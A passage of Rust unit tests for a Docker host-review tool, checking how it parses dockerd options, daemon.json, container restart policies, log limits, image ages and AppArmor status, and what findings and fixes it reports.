        assert_eq!(f.iter().find(|x| x.message.starts_with("container db publishes")).unwrap().fix, None);
        let f = exposure_findings(&all[2..], None, BindDefaults::default());
        assert_eq!(f.iter().find(|x| x.message.starts_with("container db publishes")).unwrap().fix.as_deref(), Some(FIX_BIND));
    }

    #[test]
    fn test_set_default_bind() {
        let mut doc = json!({"ip": "127.0.0.1", "live-restore": true});
        set_default_bind(&mut doc, "all", false);
        assert_eq!(doc, json!({"live-restore": true}));

        // Docker 24+: the same default for the networks compose creates; other network options are kept
        let mut doc = json!({"live-restore": true, "default-network-opts": {"bridge": {"com.docker.network.driver.mtu": "1400"}}});
        set_default_bind(&mut doc, "local", true);
        assert_eq!(
            doc,
            json!({"live-restore": true, "ip": "127.0.0.1", "default-network-opts": {"bridge": {
                "com.docker.network.driver.mtu": "1400", "com.docker.network.bridge.host_binding_ipv4": "127.0.0.1"}}})
        );
        assert_eq!(bind_defaults(Some(&doc)), BindDefaults { bridge: true, networks: true });
        set_default_bind(&mut doc, "all", true);
        assert_eq!(doc, json!({"live-restore": true, "default-network-opts": {"bridge": {"com.docker.network.driver.mtu": "1400"}}}));
        assert_eq!(bind_defaults(Some(&doc)), BindDefaults::default());
        // nothing else in there: the empty objects go too
        let mut doc = json!({});
        set_default_bind(&mut doc, "local", true);
        set_default_bind(&mut doc, "all", true);
        assert_eq!(doc, json!({}));
        // an older Docker refuses to start with a key it doesn't know: never written there
        let mut doc = json!({});
        set_default_bind(&mut doc, "local", false);
        assert_eq!(doc, json!({"ip": "127.0.0.1"}));
        assert_eq!(bind_defaults(Some(&doc)), BindDefaults { bridge: true, networks: false });
        // an address someone chose for new networks, or a value sq can't merge into, is left alone
        let mut doc = json!({"default-network-opts": {"bridge": {"com.docker.network.bridge.host_binding_ipv4": "10.0.0.5"}}});
        set_default_bind(&mut doc, "local", true);
        assert_eq!(doc["default-network-opts"]["bridge"]["com.docker.network.bridge.host_binding_ipv4"], json!("10.0.0.5"));
        set_default_bind(&mut doc, "all", true);
        assert_eq!(doc["default-network-opts"]["bridge"]["com.docker.network.bridge.host_binding_ipv4"], json!("10.0.0.5"));
        let mut doc = json!({"default-network-opts": "odd"});
        set_default_bind(&mut doc, "local", true);
        assert_eq!(doc, json!({"default-network-opts": "odd", "ip": "127.0.0.1"}));
    }

    #[test]
    fn test_restart_facts_and_daemon_facts() {
        let c = |name: &str, running: bool, restart: &str| Container {
            name: name.into(),
            running,
            restart: restart.into(),
            ..Default::default()
        };
        let list = vec![
            c("web", true, "always"),
            c("db", true, "unless-stopped"),
            c("job", true, "on-failure"),
            c("api", true, "no"),
            c("tmp", true, ""),
            c("old", false, "no"),
        ];
        let f = restart_facts(&list, false);
        assert_eq!(
            (f.running, f.stay_stopped.clone(), f.on_failure.clone()),
            (5, vec!["api".to_string(), "tmp".to_string()], vec!["job".to_string()])
        );
        assert_eq!(f.at_risk(), 3);
        assert_eq!(
            f.outcome(6),
            "2 of them will STAY stopped, for lack of a restart policy: api, tmp; job (restart policy on-failure) only comes back if it stopped with an error"
        );
        assert_eq!(f.outcome(1).split(';').next(), Some("2 of them will STAY stopped, for lack of a restart policy: api, … (+1)"));
        assert!(f.effect().starts_with("the 5 running container(s) stop; 2 of them will STAY stopped"));
        let safe = restart_facts(&list[..2], false);
        assert_eq!((safe.at_risk(), safe.outcome(6)), (0, String::new()));
        assert_eq!(safe.effect(), "the 2 running container(s) stop for a moment and come back by themselves (restart policy)");
        assert_eq!(restart_facts(&list, true).effect(), "live-restore is on, so the 5 running container(s) keep running");
        assert_eq!(restart_facts(&[], false).effect(), "no container is running now");
        assert_eq!(
            (safe.breaks().as_str(), restart_facts(&list, true).breaks().as_str()),
            ("a short outage of every container", "nothing")
        );
        assert_eq!((safe.after_reboot(4), restart_facts(&[], false).breaks()), (None, "nothing".to_string()));

        // --rm (A9): Docker deletes the container, `docker start` has nothing to start
        let mut list = list;
        list[4].auto_remove = true;
        let f = restart_facts(&list, false);
        assert_eq!((f.stay_stopped.len(), f.temporary.clone()), (2, vec!["tmp".to_string()]), "counted in both");
        assert!(
            f.outcome(6).starts_with(
                "1 of them will STAY stopped, for lack of a restart policy: api; 1 of them will be GONE (started with --rm, so Docker \
                 deletes them when they stop): tmp; job"
            ),
            "{}",
            f.outcome(6)
        );
        assert_eq!(f.at_risk(), 3);

        assert_eq!(
            [" 29.10.2\n", "20.10.24+dfsg1", "26.1.5-1", "29"].map(version_number),
            [Some((29, 10)), Some((20, 10)), Some((26, 1)), Some((29, 0))]
        );
        assert_eq!((version_number(""), version_number("Cannot connect to the Docker daemon")), (None, None));

        // the API: only what dockerd was told to listen on, not every port it holds
        let cmd = "/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock -H tcp://0.0.0.0:2375 --host=tcp://:2376 --host unix:///x.sock";
        assert_eq!(flag_tcp_hosts(&started(cmd)), vec!["0.0.0.0:2375", "0.0.0.0:2376"]);
        let local = started("dockerd --host=unix:///var/run/docker.sock --host=tcp://127.0.0.1:2375");
        assert_eq!(flag_tcp_hosts(&local), vec!["127.0.0.1:2375"]);
        assert!(flag_tcp_hosts(&started("/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock")).is_empty());
        let doc = json!({"metrics-addr": "127.0.0.1:9323"});
        assert_eq!(daemon_ports(Some(&doc), &["0.0.0.0:2375".to_string()]), vec![2375, 2377, 7946, 9323]);
        assert_eq!(daemon_ports(None, &[]), vec![2377, 7946]);

        // start of a process: boot time + start tick; the name may hold spaces and brackets
        let stat = "19 (docker (d) x) S 1 19 19 0 -1 4194560 1 2 3 4 5 6 7 8 20 0 12 0 123456 1 2";
        assert_eq!(process_start(stat, "cpu 1 2\nbtime 1700000000\nprocesses 5\n", 100), Some(1_700_001_234));
        assert_eq!(process_start("garbage", "btime 1\n", 100), None);
    }

    /// Docker starts what is stopped as well, when the restart policy says so.
    #[test]
    fn test_stopped_containers_that_start_with_docker() {
        let c = |name: &str, running: bool, restart: &str| Container {
            name: name.into(),
            id: format!("id-of-{}", name),
            image: "postgres:16".into(),
            running,
            status: if running { "running" } else { "exited" }.into(),
            restart: restart.into(),
            started: Some(1_700_000_000),
            ..Default::default()
        };
        assert!(starts_with_docker(&c("old", false, "always")) && !starts_with_docker(&c("db", true, "always")));
        // `docker stop` counts for this one only
        assert!(!starts_with_docker(&c("old", false, "unless-stopped")) && !starts_with_docker(&c("old", false, "no")));
        assert!(starts_with_docker(&Container { exit_code: 137, ..c("job", false, "on-failure") }));
        assert!(!starts_with_docker(&c("job", false, "on-failure")), "it ended without an error");
        assert!(!starts_with_docker(&Container { started: None, status: "created".into(), ..c("new", false, "always") }));
        assert!(!starts_with_docker(&Container { service: "api".into(), ..c("api.1.x", false, "always") }));

        let list = [c("db", true, "unless-stopped"), c("db-old", false, "always")];
        let f = restart_facts(&list, false);
        assert_eq!((f.running, f.not_back(), f.at_risk(), f.revived.as_slice()), (1, 0, 1, ["db-old".to_string()].as_slice()));
        let also = "Docker also starts 1 that is stopped now, by its restart policy: db-old";
        assert_eq!(
            f.effect(),
            format!("the 1 running container(s) stop for a moment and come back by themselves (restart policy); {}", also)
        );
        assert!(f.breaks().starts_with("a short outage of every container; a container that was stopped because"), "{}", f.breaks());
        assert_eq!(f.after_reboot(4).as_deref(), Some(also));
        assert!(effect_lines(&f)[0].starts_with(&color::yellow("⚠")), "{:?}", effect_lines(&f));
        // the same with live-restore, and when nothing runs
        assert_eq!(
            restart_facts(&list, true).effect(),
            format!("live-restore is on, so the 1 running container(s) keep running; {}", also)
        );
        assert!(restart_facts(&list, true).breaks().starts_with("a container that was stopped because"));
        assert_eq!(restart_facts(&list[1..], false).effect(), format!("no container is running now; {}", also));
        let bots: Vec<Container> = ["a", "b"].map(|n| c(n, false, "always")).to_vec();
        assert_eq!(restart_facts(&bots, false).revival(1), "Docker also starts 2 that are stopped now, by their restart policy: a, … (+1)");

        // two servers on one data folder
        let on = |source: &str, base: Container| Container {
            mounts: vec![Mount { source: source.into(), target: "/var/lib/postgresql/data".into(), rw: true, ..Default::default() }],
            ..base
        };
        let (db, old) = (on("/srv/db", c("db", true, "always")), on("/srv/db", c("db-old", false, "always")));
        let review = |list: &[Container]| {
            let s = DockerState { installed: true, running: true, containers: Some(list.to_vec()), ..Default::default() };
            let running: Vec<&Container> = list.iter().filter(|c| c.running).collect();
            let mut f = Vec::new();
            review_stopped(&s, &running, &mut f);
            f
        };
        let f = review(&[db.clone(), old.clone(), c("bot", false, "always")]);
        assert_eq!(f.iter().map(|x| x.key.as_str()).collect::<Vec<_>>(), ["two-on-one-data:db-old", ""]);
        assert!(f[0].message.contains("next to db, which works on the same data"), "{}", f[0].message);
        assert_eq!(f[0].fix, Some(sys::sudo("docker update --restart no db-old")));
        assert!(!f[1].is_open() && f[1].message.contains("reboot or restart of Docker: bot ("), "{}", f[1].message);
        // another folder, or a program that only looks at the files (a file browser): no second server there
        assert_eq!(review(&[on("/srv/new", db.clone()), old.clone()]).iter().filter(|x| x.is_open()).count(), 0);
        let files = Container { image: "filebrowser/filebrowser".into(), ..db };
        assert_eq!(review(&[files, old]).iter().filter(|x| x.is_open()).count(), 0);
        assert!(review(&[c("db", true, "always")]).is_empty());
        assert!(keep_down("db-old", Engine::Rootless) == "docker update --restart no db-old && docker stop db-old");
    }

    /// dockerd as it runs with this command line, without a unit.
    fn started(cmdline: &str) -> Dockerd {
        dockerd_of(&[], &split_words(cmdline), Some(1))
    }

    fn state(doc: Option<Value>, containers: Option<Vec<Container>>) -> DockerState {
        DockerState { installed: true, running: true, daemon_json: doc, containers, root_reads: true, ..Default::default() }
    }

    #[test]
    fn test_review_cases() {
        assert_eq!(review(&DockerState::default())[0].message, "Docker is not installed (skipped)");

        // every Docker without a daemon.json: a problem that comes one day, not one that is there now
        let f = review(&state(None, Some(vec![])));
        assert_eq!((f[0].level, f[0].key.as_str(), f[0].fix.as_deref()), (sys::Level::Warn, "no-log-limit", Some(FIX_UPDATE)));

        let big = Container {
            name: "web".into(),
            running: true,
            driver: "json-file".into(),
            path: "/p".into(),
            bytes: Some(3 << 30),
            ..Default::default()
        };
        let f = review(&state(Some(json!({"log-opts": {"max-size": "10m", "max-file": "3"}})), Some(vec![big.clone()])));
        assert_eq!(f[0].message, "log-opts max-size=10m max-file=3");
        assert!(f.iter().any(|x| x.level == sys::Level::Warn && x.message.starts_with("1 container(s) created before the limit")));
        assert!(f.iter().any(|x| x.level == sys::Level::Warn && x.message.starts_with("container logs use 3.0G")));

        // big, but each within the limit it was given: nothing that clean would empty, so no advice to run it
        let limited = Container { name: "chatty".into(), max_size: Some("4g".into()), ..big.clone() };
        let f = review(&state(None, Some(vec![limited.clone()])));
        assert!(!f.iter().any(|x| x.is_open() && x.message.contains("log")), "{:?}", f);
        assert!(f[0].level == sys::Level::Info && f[0].message.contains("a new one without it would log without end"), "{:?}", f);
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message.starts_with("container logs use 3.0G")));
        // stopped, its log can go
        let f = review(&state(None, Some(vec![Container { running: false, ..limited }])));
        assert!(f.iter().any(|x| x.key == "container-logs-big" && x.fix.as_deref() == Some(FIX_CLEAN)), "{:?}", f);

        let f = review(&state(Some(json!({"log-driver": "journald"})), Some(vec![])));
        assert_eq!(sys::worst_level(&f), sys::Level::Ok);

        // a container that logs to json-file without a limit while the daemon's default is another driver
        let own =
            Container { name: "legacy".into(), running: true, restart: "always".into(), driver: "json-file".into(), ..Default::default() };
        let f = review(&state(Some(json!({"log-driver": "journald"})), Some(vec![own.clone()])));
        assert!(
            f.iter()
                .any(|x| x.level == sys::Level::Warn
                    && x.message.starts_with("1 container(s) log to json-file without a size limit: legacy")),
            "{:?}",
            f
        );
        // ... and not twice when the daemon-wide warning already says it
        let f = review(&state(None, Some(vec![own.clone()])));
        assert!(f[0].key == "no-log-limit" && !f.iter().any(|x| x.is_open() && x.message.contains("legacy")), "{:?}", f);

        // running without a restart policy: down after the next reboot
        let web = Container { name: "web".into(), running: true, restart: "no".into(), ..Default::default() };
        let job = Container { name: "job".into(), running: true, restart: "on-failure".into(), ..Default::default() };
        let stopped = Container { name: "old".into(), restart: "no".into(), ..Default::default() };
        let mut s = state(Some(json!({"log-opts": {"max-size": "10m"}})), Some(vec![web, job, own, stopped]));
        let f = review(&s);
        let policy = f.iter().find(|x| x.key == "no-restart-policy:web").expect("policy");
        assert_eq!(policy.level, sys::Level::Warn);
        assert!(policy.fix.as_deref().is_some_and(|x| x.ends_with("docker update --restart unless-stopped web")), "{:?}", policy.fix);
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message.starts_with("restart policy on-failure: job:")));
        assert!(!f.iter().any(|x| x.key.contains("old") || x.message.contains(" old")), "a stopped container is not a finding: {:?}", f);

        // daemon.json written after dockerd started: nothing of it is in effect yet
        assert!(!f.iter().any(|x| x.message.contains("was changed after Docker started")));
        s.pending_restart = true;
        let f = review(&s);
        let pending = f.iter().find(|x| x.message.contains("was changed after Docker started")).expect("pending");
        assert_eq!(pending.level, sys::Level::Info);
        assert!(
            pending.details[1].contains("a restart: the 3 running container(s) stop; 1 of them will STAY stopped"),
            "{:?}",
            pending.details
        );
        assert!(render_show(&s).contains("(changed after Docker started: not in effect yet)"));

        let mut bad = state(None, None);
        bad.daemon_json_error = Some("not valid JSON: x".into());
        assert_eq!(review(&bad)[0].level, sys::Level::Fail);
        assert!(review(&bad).iter().any(|x| x.unchecked && x.message == "containers not checked: Docker does not answer"));
        bad.root_reads = false;
        // no rights to read it is not a failure of the server
        bad.daemon_json_error = Some(UNREADABLE.into());
        let f = review(&bad);
        assert!(f[0].unchecked && f[0].message.starts_with("/etc/docker/daemon.json needs root to read"), "{:?}", f);
        assert!(f.iter().any(|x| x.unchecked && x.message.starts_with("containers not checked: that needs root")));
    }

    #[test]
    fn test_inspect_state_and_image_fields() {
        // `docker inspect` (Docker 20.10): the state of the last run, the image, the AppArmor profile
        let list = parse_inspect(
            r#"[{"Id":"aa11","Name":"/web","RestartCount":3,"Image":"sha256:96868d","AppArmorProfile":"docker-default",
              "State":{"Status":"exited","Running":false,"OOMKilled":true,"ExitCode":137,"StartedAt":"2026-12-13T13:11:16.090933806Z",
                "FinishedAt":"2026-12-13T13:11:18.229848849Z","Health":{"Status":"unhealthy"}},
              "Config":{"Image":"nginx:1.27-alpine","Labels":{}},"HostConfig":{}},
             {"Name":"/new","Image":"sha256:1f","State":{"Status":"created","StartedAt":"0001-01-01T00:00:00Z","FinishedAt":"0001-01-01T00:00:00Z"},
              "Config":{"Image":"app"},"HostConfig":{}},
             {"Name":"/db","State":{"Status":"running","Running":true},"HostConfig":{},"Config":{"Image":"postgres:17",
              "Env":["PATH=/bin","POSTGRES_PASSWORD=hunter2","POSTGRES_DB=shop","PGDATA=/data/pg","MY_POSTGRES_DB=no","MYSQL_DATABASE="]}}]"#,
        );
        // what is in a database, by the variables of its image
        assert_eq!((&list[2].databases[..], list[2].pgdata.as_str()), (&["shop".to_string()][..], "/data/pg"));
        assert!(list[0].databases.is_empty());
        let web = &list[0];
        assert_eq!(
            (web.image.as_str(), web.image_id.as_str(), web.apparmor.as_str()),
            ("nginx:1.27-alpine", "sha256:96868d", "docker-default")
        );
        assert_eq!((web.restart_count, web.exit_code, web.oom_killed, web.health.as_str()), (3, 137, true, "unhealthy"));
        assert_eq!(web.started, sys::parse_iso_epoch("2026-12-13T13:11:16Z"));
        assert_eq!(web.finished.zip(web.started).map(|(end, start)| end - start), Some(2));
        // never started: Docker writes the year 1. No health check, no AppArmor: empty
        let new = &list[1];
        assert_eq!((new.started, new.finished, new.health.as_str(), new.apparmor.as_str()), (None, None, "", ""));
        assert_eq!((new.restart_count, new.exit_code, new.oom_killed), (0, 0, false));
        assert_eq!((docker_time("0001-01-01T00:00:00Z"), docker_time(""), docker_time("garbage")), (None, None, None));
    }

    /// `docker image ls --no-trunc --format '{{.ID}}\t{{.Repository}}\t{{.Tag}}\t{{.CreatedAt}}'`
    const IMAGES: &str = "sha256:new\tnginx\t1.27-alpine\t2026-11-20 08:00:00 +0000 UTC\n\
                          sha256:old\t<none>\t<none>\t2025-04-16 14:50:31 +0000 UTC\n\
                          sha256:app\tghcr.io/acme/app\t2.3\t2026-10-01 10:00:00 +0700 WIB\n\
                          sha256:nodate\tscratchy\tlatest\t1970-01-01 00:00:00 +0000 UTC\n\
                          broken line\n";

    #[test]
    fn test_images() {
        let images = parse_images(IMAGES);
        assert_eq!(images.len(), 4);
        assert_eq!((images[0].id.as_str(), images[0].name.as_str()), ("sha256:new", "nginx:1.27-alpine"));
        assert_eq!(images[0].built, sys::parse_iso_epoch("2026-11-20T08:00:00Z"));
        assert_eq!(images[2].built, sys::parse_iso_epoch("2026-10-01T03:00:00Z"), "the offset is read");
        assert_eq!(images[3].built, None, "the year 1970 is what a build without a date looks like");
        assert_eq!((image_time("0001-01-01 00:00:00 +0000 UTC"), image_time(""), image_time("yesterday")), (None, None, None));

        assert_eq!(image_ref("nginx").as_deref(), Some("nginx:latest"));
        assert_eq!(image_ref("docker.io/library/nginx:1.27-alpine").as_deref(), Some("nginx:1.27-alpine"));
        assert_eq!(image_ref("docker.io/grafana/grafana").as_deref(), Some("grafana/grafana:latest"));
        assert_eq!(image_ref("localhost:5000/app").as_deref(), Some("localhost:5000/app:latest"));
        assert_eq!(image_ref("ghcr.io/acme/app:2.3").as_deref(), Some("ghcr.io/acme/app:2.3"));
        // an id or a digest names one build for good: there is no "newer one under the same name"
        assert_eq!(
            (image_ref("sha256:96868d"), image_ref("96868d1a2b3c"), image_ref("nginx@sha256:aa"), image_ref("")),
            (None, None, None, None)
        );

        let c = |name: &str, image: &str, id: &str| Container {
            name: name.into(),
            image: image.into(),
            image_id: id.into(),
            ..Default::default()
        };
        let mut list = vec![
            c("web", "nginx:1.27-alpine", "sha256:old"),
            c("app", "ghcr.io/acme/app:2.3", "sha256:app"),
            c("gone", "x:1", "sha256:removed"),
            c("fresh", "docker.io/library/nginx:1.27-alpine", "sha256:new"),
        ];
        apply_images(&mut list, &images);
        assert_eq!(list[0].image_built, sys::parse_iso_epoch("2025-04-16T14:50:31Z"));
        assert_eq!(list[0].image_newer, images[0].built, "the name now belongs to a newer build");
        assert_eq!((list[1].image_built, list[1].image_newer), (images[2].built, None));
        assert_eq!((list[2].image_built, list[2].image_newer), (None, None), "the image was removed");
        assert_eq!((list[3].image_built, list[3].image_newer), (images[0].built, None), "it runs the newest build of its name");
        // the list has the images without a name only with -a from Docker 29 on: without it this check never fired there
        assert!(IMAGE_LS.starts_with("image ls -a "), "{}", IMAGE_LS);
        let mut named_only = vec![c("web", "nginx:1.27-alpine", "sha256:old")];
        apply_images(&mut named_only, &images[..1]);
        assert_eq!((named_only[0].image_built, named_only[0].image_newer), (None, None), "what happened without -a");
        // the graph drivers of Docker 29 keep the repository (`nginx:<none>`); Podman writes ids without `sha256:`
        let other = parse_images(
            "sha256:old\tnginx\t<none>\t2025-04-16 14:50:31 +0000 UTC\nnew\tdocker.io/library/nginx\t1.27-alpine\t2026-11-20 08:00:00 +0000 UTC\n",
        );
        let mut web = vec![c("web", "docker.io/library/nginx:1.27-alpine", "old"), c("fresh", "nginx:1.27-alpine", "sha256:new")];
        apply_images(&mut web, &other);
        assert_eq!((web[0].image_built, web[0].image_newer), (images[1].built, images[0].built));
        assert_eq!((web[1].image_built, web[1].image_newer), (images[0].built, None));

        let labels: Vec<String> = [0, 1, 45, 200, 900].iter().map(|d| age_label(*d)).collect();
        assert_eq!(labels, vec!["less than a day", "1 day", "45 days", "6 months", "2.5 years"]);
        assert_eq!(short_image("nginx:1.27"), "nginx:1.27");
        let long = short_image("registry.example.com/team/project/service/backend-api:2026.12.01-abcdef0");
        assert!(long.starts_with('…') && long.ends_with("backend-api:2026.12.01-abcdef0") && long.chars().count() == 46, "{}", long);
    }

    #[test]
    fn test_review_images() {
        let now = sys::parse_iso_epoch("2026-12-14T00:00:00Z").unwrap();
        let day = 86_400;
        let c = |name: &str, image: &str, age_days: i64| Container {
            name: name.into(),
            image: image.into(),
            running: true,
            image_built: Some(now - age_days * day),
            ..Default::default()
        };
        // nothing runs, or the time of this run is not known: nothing to say
        let stopped = Container { running: false, ..c("old", "x:1", 900) };
        assert!(review_images(&[], now).is_empty() && review_images(std::slice::from_ref(&stopped), now).is_empty());
        assert!(review_images(&[c("a", "x:1", 400)], 0).is_empty());

        let f = review_images(&[c("web", "nginx:1.27-alpine", 30), c("db", "postgres:17", 100), stopped], now);
        assert_eq!(f.len(), 1);
        let young = "the images of the 2 running container(s) are less than 6 months old (oldest: postgres:17, 3 months)";
        assert_eq!((f[0].level, f[0].message.as_str()), (sys::Level::Ok, young));

        let same = review_images(&[c("a", "nginx:1", 607), c("b", "nginx:1", 607)], now);
        assert!(same.len() == 1 && same[0].details[0] == "built 2025-04-16 · used by a, b", "one line per image: {:?}", same);

        // the oldest image first
        let mut web = c("web", "nginx:1.27-alpine", 607);
        web.ports = vec![PortBinding { host_ip: "0.0.0.0".into(), host_port: 8080, container_port: 80, proto: "tcp".into() }];
        let mut web2 = c("web2", "nginx:1.27-alpine", 607);
        web2.image_newer = Some(now - 10 * day);
        let mystery = Container { image_built: None, ..c("mystery", "scratchy", 0) };
        let f = review_images(&[c("db", "postgres:17", 100), web, web2, c("legacy", "acme/old:3", 1_200), mystery], now);
        assert_eq!(
            f.iter().filter(|x| x.is_open()).map(|x| x.key.as_str()).collect::<Vec<_>>(),
            vec!["old-image:acme/old:3", "old-image:nginx:1.27-alpine", "newer-image:nginx:1.27-alpine"],
            "100 days is not old; the key has no age in it"
        );
        assert!(f[0].level == sys::Level::Warn && f[1].level == sys::Level::Warn);
        assert_eq!(f[0].message, "image acme/old:3 was built 3.3 years ago: the software inside has had no fixes since");
        assert_eq!(f[0].details[0], "built 2023-09-01 · used by legacy");
        assert_eq!(f[1].details[0], "built 2025-04-16 · used by web · published port 8080", "web2 has a newer one waiting");
        assert!(
            f[0].details.iter().any(|d| d.contains("name:1.2.3")) && !f[1].details.iter().any(|d| d.contains("name:1.2.3")),
            "said once"
        );
        // D4: the advice says what happens to the data
        assert!(
            f[0].details.iter().any(|d| d.contains("create the container again (named volumes stay, files written inside")),
            "{:?}",
            f[0]
        );
        let unknown = f.iter().find(|x| x.message.starts_with("image age not known")).expect("unknown");
        assert_eq!(unknown.level, sys::Level::Info);
        assert!(unknown.message.ends_with(": mystery"));
        let waiting = f.iter().find(|x| x.key == "newer-image:nginx:1.27-alpine").expect("waiting");
        assert_eq!(waiting.level, sys::Level::Warn);
        assert_eq!(waiting.message, "a newer nginx:1.27-alpine is already on this server, but the old one still runs in: web2");
        assert_eq!(waiting.details[0], "in use: built 2025-04-16 · waiting: built 2026-12-04");
        assert!(!f.iter().any(|x| x.level == sys::Level::Ok));

        // the topic's review carries them, and the show table marks what is old and what waits for a new image
        let limits = json!({"log-opts": {"max-size": "10m", "max-file": "3"}});
        let old_web = Container { restart: "always".into(), image_newer: Some(now - day), ..c("web", "nginx:1.27-alpine", 607) };
        let mut s = state(Some(limits), Some(vec![old_web, Container { running: false, ..c("job", "acme/job:1", 3) }]));
        assert!(!review(&s).iter().any(|x| x.message.contains("image")), "without the time of this run: no ages");
        s.now = now;
        assert!(review(&s).iter().any(|x| x.key == "newer-image:nginx:1.27-alpine"));
        let out = render_show(&s);
        assert!(out.contains("2025-04-16 (20 months ago)") && out.contains("a newer one is on this server"), "{}", out);
        assert!(out.contains("acme/job:1") && out.contains("2026-12-11 (3 days ago)") && out.contains("stopped"), "{}", out);
    }

    #[test]
    fn test_apparmor_in_docker() {
        // `docker info --format '{{json .}}'`
        let info = |security: &str| parse_info(&format!(r#"{{"ServerVersion":"27.3.1","SecurityOptions":{}}}"#, security)).expect("info");
        assert!(info(r#"["name=apparmor","name=seccomp,profile=builtin","name=cgroupns"]"#).has("apparmor"));
        assert!(!info(r#"["name=seccomp,profile=default","name=cgroupns"]"#).has("apparmor"));
        assert_eq!(info("null").security, None, "not said is not the same as off");

        let web = Container {
            name: "web".into(),
            running: true,
            restart: "always".into(),
            driver: "json-file".into(),
            max_size: Some("10m".into()),
            apparmor: "docker-default".into(),
            ..Default::default()
        };
        let mut s = state(Some(json!({"log-opts": {"max-size": "10m", "max-file": "3"}})), Some(vec![web.clone()]));
        // the kernel has AppArmor on, Docker does not use it: the package is missing, or Docker started before it
        s.host_apparmor = true;
        s.apparmor = Some(false);
        let f = review(&s);
        let warned = f.iter().find(|x| x.message.starts_with("Docker runs its containers without AppArmor")).expect("warned");
        assert_eq!((warned.level, warned.fix.as_deref()), (sys::Level::Warn, None));
        assert!(warned.details[0].contains("apt-get install -y apparmor") && warned.details[0].contains("systemctl restart docker"));
        s.apparmor_parser = true;
        let f = review(&s);
        let warned = f.iter().find(|x| x.message.starts_with("Docker runs its containers without AppArmor")).expect("warned");
        assert!(warned.details[0].contains("Docker looks for AppArmor when it starts") && !warned.details[0].contains("apt-get"));
        assert!(render_show(&s).contains("not used by Docker, although the kernel has it on"));

        // Docker uses it: one container opted out. A privileged one is unconfined anyway and is named as privileged
        s.apparmor = Some(true);
        let free = Container { name: "free".into(), apparmor: "unconfined".into(), ..web.clone() };
        let root = Container { name: "root".into(), apparmor: "unconfined".into(), privileged: true, ..web.clone() };
        s.containers = Some(vec![web, free, root]);
        let f = review(&s);
        let named = f.iter().find(|x| x.message.starts_with("AppArmor is switched off for: ")).expect("named");
        assert_eq!(named.level, sys::Level::Info);
        assert!(named.message.starts_with("AppArmor is switched off for: free (security_opt apparmor=unconfined)"), "{}", named.message);
        assert!(!f.iter().any(|x| x.message.starts_with("Docker runs its containers without AppArmor")));
        assert!(render_show(&s).contains("containers are confined (profile docker-default)"));

        // a kernel without AppArmor: nothing for Docker to use, and `sq linux sysctl` is where that is said
        s.apparmor = Some(false);
        s.host_apparmor = false;
        assert!(!review(&s).iter().any(|x| x.message.contains("AppArmor")));
        assert!(!render_show(&s).contains("AppArmor"));
    }

    #[test]
    fn test_to_prompt_size() {
        assert_eq!(to_prompt_size("10m"), "10M");
        assert_eq!(to_prompt_size("100mb"), "100M");
        assert_eq!(to_prompt_size("weird"), DEFAULT_MAX_SIZE);
    }

    fn port(ip: &str, host: u16, container: u16) -> PortBinding {
        PortBinding { host_ip: ip.into(), host_port: host, container_port: container, proto: "tcp".into() }
    }

    /// The details of a finding without colors, one per line.
    fn details(f: &Finding) -> String {
        f.details.iter().map(|d| plain(d)).collect::<Vec<_>>().join("\n")
    }

    // ---- A2: options on dockerd's command line --------------------------------------------------------------------

    /// `systemctl cat docker.service` of Debian's docker.io (shortened).
    const UNIT_DEBIAN: &str = "# /usr/lib/systemd/system/docker.service\n[Unit]\nDescription=Docker Application Container Engine\n\n\
        [Service]\nType=notify\n# the default is not to use systemd for cgroups because the delegate issues still\n\
        EnvironmentFile=-/etc/default/docker\n\
        ExecStart=/usr/sbin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock $DOCKER_OPTS\n\
        ExecReload=/bin/kill -s HUP $MAINPID\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n";
    /// The same of Docker's own package.
    const UNIT_CE: &str = "# /lib/systemd/system/docker.service\n[Service]\nType=notify\n\
        ExecStart=/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock\nExecReload=/bin/kill -s HUP $MAINPID\n";

    fn unit(cat: &str, files: &[(&str, &str)]) -> Dockerd {
        let read = |path: &str| files.iter().find(|(p, _)| *p == path).map(|(_, text)| text.to_string());
        dockerd_of(&unit_command(cat, &read), &[], None)
    }

    #[test]
    fn test_options_of_the_unit() {
        // nothing but the package's own line
        let plain = unit(UNIT_CE, &[]);
        assert_eq!(plain.args, vec!["-H", "fd://", "--containerd=/run/containerd/containerd.sock"]);
        assert_eq!(plain.next.iter().map(|f| f.key.as_str()).collect::<Vec<_>>(), vec!["hosts", "containerd"]);
        assert!(plain.sets("log-opts").is_none() && plain.sets("ip").is_none());

        // Debian's /etc/default/docker: no such file, only comments, options
        assert_eq!(unit(UNIT_DEBIAN, &[]).args.len(), 3, "an unset $DOCKER_OPTS is no word at all");
        let default = "# Use DOCKER_OPTS to modify the daemon startup options.\n#DOCKER_OPTS=\"--dns 8.8.8.8\"\n";
        assert_eq!(unit(UNIT_DEBIAN, &[(DEFAULT_FILE, default)]).args.len(), 3);
        let default = "DOCKER_OPTS=\"--log-opt max-size=5m --log-opt=max-file=2 --ip 127.0.0.1\"\n";
        let d = unit(UNIT_DEBIAN, &[(DEFAULT_FILE, default)]);
        let flag = d.sets("log-opts").expect("log-opts");
        assert_eq!((flag.value.as_str(), flag.from.as_str()), ("max-size=5m", "/etc/default/docker"));
        assert_eq!(flag.describe(), "--log-opt max-size=5m in /etc/default/docker");
        assert_eq!(d.sets("ip").map(|f| f.value.as_str()), Some("127.0.0.1"));

        // a drop-in: the empty ExecStart= drops the package's line, the new one is said with its own file
        let override_conf = format!(
            "{}\n# /etc/systemd/system/docker.service.d/override.conf\n[Service]\nEnvironment=\"OPTS=--default-network-opt=bridge={}=127.0.0.1\"\n\
             ExecStart=\nExecStart=/usr/bin/dockerd -H fd:// \\\n  --log-driver=json-file --live-restore $OPTS\n",
            UNIT_CE, NET_BIND_OPT
        );
        let d = unit(&override_conf, &[]);
        assert_eq!(d.args.len(), 5, "{:?}", d.args);
        let flag = d.sets("default-network-opts").expect("default-network-opts");
        assert_eq!(flag.from, "/etc/systemd/system/docker.service.d/override.conf");
        assert!(d.sets("containerd").is_none(), "only the last ExecStart counts");
        assert_eq!(d.sets("live-restore").map(|f| f.value.as_str()), Some(""), "$OPTS is not the value of --live-restore");

        // `-Hfd://`, `-H=…`, `-D`, `${VAR}` inside a word, quotes
